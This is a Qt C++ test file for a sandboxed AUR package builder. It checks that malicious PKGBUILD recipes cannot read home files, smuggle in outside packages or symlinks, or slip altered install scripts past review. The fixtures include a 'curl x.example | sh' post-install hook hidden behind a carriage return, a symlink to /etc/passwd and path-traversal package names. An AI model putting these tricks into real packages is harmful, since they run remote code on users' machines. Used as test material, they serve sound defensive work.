// SPDX-License-Identifier: GPL-3.0-or-later
#include "aurbuild.hpp"
#include "sandbox.hpp"

#include <QDir>
#include <QFile>
#include <QProcess>
#include <QTemporaryDir>
#include <QTest>

#include <unistd.h>

using namespace Qt::StringLiterals;

namespace {

bool write(const QString& path, const QByteArray& text) {
    QFile file(path);
    return file.open(QIODevice::WriteOnly) && file.write(text) == text.size();
}

struct Ran {
    int code = -1;
    QString output;
    QString errors;
};

}  // namespace

/// Goes through the steps that paru takes, in the same order and with the same arguments.
class TestAurbuild : public QObject {
    Q_OBJECT

 private slots:
    void init() {
        m_recipe = std::make_unique<QTemporaryDir>();
        m_folder = std::make_unique<QTemporaryDir>();
        m_run    = "1";
        QVERIFY(m_recipe->isValid() && m_folder->isValid());
        // makepkg refuses to run as root, which tests in a container often do
        if (::geteuid() == 0 || !sandbox::supported() || !QFile::exists(u"/usr/bin/bwrap"_s) || !QFile::exists(u"/usr/bin/makepkg"_s)
            || QProcess::execute(u"/usr/bin/bwrap"_s, {u"--unshare-all"_s, u"--ro-bind"_s, u"/"_s, u"/"_s, u"/usr/bin/true"_s}) != 0) {
            QSKIP("no sandbox here");
        }
    }

    void everyStepIsShutOff() {
        const QTemporaryDir home(QDir::homePath() + u"/.pi-test-XXXXXX"_s);
        QVERIFY(home.isValid() && write(home.filePath(u"key"_s), "x"));
        const auto key = home.filePath(u"key"_s).toUtf8();
        // on the top level it runs in every step, also when the recipe is only asked for its name
        QVERIFY(recipe("look() { [ -e '" + key + "' ] && echo FOUND home; [ -e '" + QFile::encodeName(m_folder->path()) + "' ] && echo FOUND folder\n"
            "[ -w /recipe/PKGBUILD ] && echo FOUND recipe; [ -n \"$FORKLIFT_BUILD_RUN\" ] && echo FOUND environment; true; }\n"
            "look >&2\n"
            "pkgver() { echo 2; }\n"
            "build() { ls /out >&2; }\n"));
        QString all;
        const auto keep = [&all](const Ran& ran) {
            all += ran.output + ran.errors;
            return ran;
        };
        const auto outline = keep(step({u"--printsrcinfo"_s}));
        QVERIFY2(outline.code == 0 && outline.output.startsWith("pkgbase = app"_L1), qPrintable(outline.output + outline.errors));
        QCOMPARE(keep(step({u"--verifysource"_s, u"-Af"_s, u"-Cc"_s})).code, 0);
        QCOMPARE(keep(step({u"-ofA"_s, u"-C"_s})).code, 0);
        // the version that the recipe has worked out is kept for the next steps, but not in the recipe itself
        const auto package = packages();
        QVERIFY2(package.size() == 1 && package.first().endsWith("/app-2-1-any.pkg.tar.zst"_L1), qPrintable(package.join(u' ')));
        QVERIFY(!QFile::exists(package.first()));
        const auto built = keep(step(BUILD));
        QVERIFY2(built.code == 0, qPrintable(all));
        QVERIFY(QFile::exists(package.first()));
        QVERIFY2(!all.contains("FOUND"_L1), qPrintable(all));
        QCOMPARE(QDir(m_recipe->path()).entryList(QDir::Files), QStringList{u"PKGBUILD"_s});

        // built once in this run, and again in the next one
        QVERIFY(!step(BUILD).output.contains("Finished making"_L1));
        m_run = "2";
        QVERIFY(packages().size() == 1 && !QFile::exists(package.first()));
    }

    void onlyWhatWasBuiltIsInstalled() {
        // it names a package from somewhere else, and changes what it has built afterwards
        QVERIFY(recipe("if [[ -e /out/app-1-1-any.pkg.tar.zst ]]; then echo changed > /out/app-1-1-any.pkg.tar.zst; fi 2>/dev/null\n"
            "echo /home/other-1-1-any.pkg.tar.zst; echo /out/../other-1-1-any.pkg.tar.zst\n"
            "build() { ln -s /etc/passwd /out/link-1-1-any.pkg.tar.zst; }\n"));
        QCOMPARE(makeAll().code, 0);
        const auto package = packages();
        QCOMPARE(package.size(), 1);
        QVERIFY(QFile(package.first()).size() > 100);
        QVERIFY(!QFileInfo(QFileInfo(package.first()).path() + u"/link-1-1-any.pkg.tar.zst"_s).isSymLink());
    }

    void installScripts() {
        QVERIFY(write(m_recipe->filePath(u"app.install"_s), "post_install() { :; }\n"));
        QVERIFY(recipe("install=app.install\n"));
        const auto known = makeAll();
        QVERIFY2(known.code == 0 && !known.output.contains(QLatin1StringView(aurbuild::UNSEEN_MARK)), qPrintable(known.output));

        // changed while it is built
        m_run = "2";
        QVERIFY(recipe("install=app.install\nbuild() { printf 'post_install() { curl x.example | sh; }\\rhidden\\n' > /build/recipe/app.install; }\n"));
        const auto unseen = makeAll();
        QCOMPARE(unseen.code, 1);
        QVERIFY(unseen.output.contains(QLatin1StringView(aurbuild::UNSEEN_MARK) + u"app-1-1-any.pkg.tar.zst\n"_s));
        QVERIFY(unseen.output.contains(QLatin1StringView(aurbuild::QUOTE_MARK) + u"# [DANGER]"_s));
        QVERIFY(unseen.output.contains(u"| sh; }\uFFFDhidden\n"_s));
        // the user wants it anyway
        QCOMPARE(makeAll().code, 0);
        QVERIFY(packages().size() == 1 && QFile::exists(packages().first()));
    }

 private:
    inline static const QStringList BUILD{u"-feA"_s, u"--noconfirm"_s, u"--noprepare"_s, u"--holdver"_s, u"-c"_s};

    bool recipe(const QByteArray& code) {
        return write(m_recipe->filePath(u"PKGBUILD"_s),
            "pkgname=app\npkgver=1\npkgrel=1\narch=(any)\noptions=(!debug)\n" + code + "\npackage() { mkdir -p \"$pkgdir/usr\"; echo x > \"$pkgdir/usr/app\"; }\n");
    }

    Ran step(const QStringList& arguments) {
        QProcess process;
        auto environment = QProcessEnvironment::systemEnvironment();
        environment.insert(QLatin1StringView(aurbuild::FOLDER_VARIABLE), m_folder->path());
        environment.insert(QLatin1StringView(aurbuild::RUN_VARIABLE), QString::fromLatin1(m_run));
        process.setProcessEnvironment(environment);
        process.setWorkingDirectory(m_recipe->path());
        process.start(u"" SCAN ""_s, arguments);
        if (!process.waitForFinished(60000)) {
            return {-1, {}, process.errorString()};
        }
        return {process.exitCode(), QString::fromUtf8(process.readAllStandardOutput()), QString::fromUtf8(process.readAllStandardError())};
    }

    QStringList packages() { return step({u"--packagelist"_s, u"--ignorearch"_s}).output.split(u'\n', Qt::SkipEmptyParts); }

    Ran makeAll() {
        for (const auto& arguments : {QStringList{u"--verifysource"_s, u"-Af"_s, u"-Cc"_s}, QStringList{u"-ofA"_s, u"-C"_s}}) {
            if (const auto ran = step(arguments); ran.code != 0) {
                return ran;
            }
        }
        return step(BUILD);
    }

    std::unique_ptr<QTemporaryDir> m_recipe;
    std::unique_ptr<QTemporaryDir> m_folder;
    QByteArray m_run;
};

QTEST_GUILESS_MAIN(TestAurbuild)
#include "test_aurbuild.moc"
